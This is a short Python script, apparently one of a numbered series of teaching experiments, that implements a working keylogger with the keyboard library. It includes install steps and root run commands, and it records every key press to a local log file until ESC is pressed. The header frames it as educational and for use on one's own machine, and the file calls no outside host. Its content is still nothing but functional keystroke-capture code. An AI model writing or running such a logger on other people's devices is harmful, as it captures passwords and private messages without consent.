#!/usr/bin/env python3
# Experiment 7 - Keylogger (Method B: keyboard library)
# Use on WAYLAND, or whenever Method A creates no log file. Works on X11 too.
# Needs ROOT (it reads /dev/input directly). Educational use on your OWN machine only.
#
# Install:  pip install keyboard
# Run (in a venv, point sudo at the venv's python, NOT system python3):
#     cd ~/key
#     sudo .venv/bin/python experiment7_keylogger_keyboard.py
# Or install for system python:
#     sudo pip install keyboard --break-system-packages
#     sudo python3 experiment7_keylogger_keyboard.py

import keyboard   # different library from pynput

LOG_FILE = "keystrokes.log"

def on_key(event):
    with open(LOG_FILE, "a") as f:
        f.write(event.name + " ")

keyboard.on_press(on_key)
print("Logging... press ESC to stop")
keyboard.wait("esc")   # blocks here until ESC is pressed
print("Stopped.")
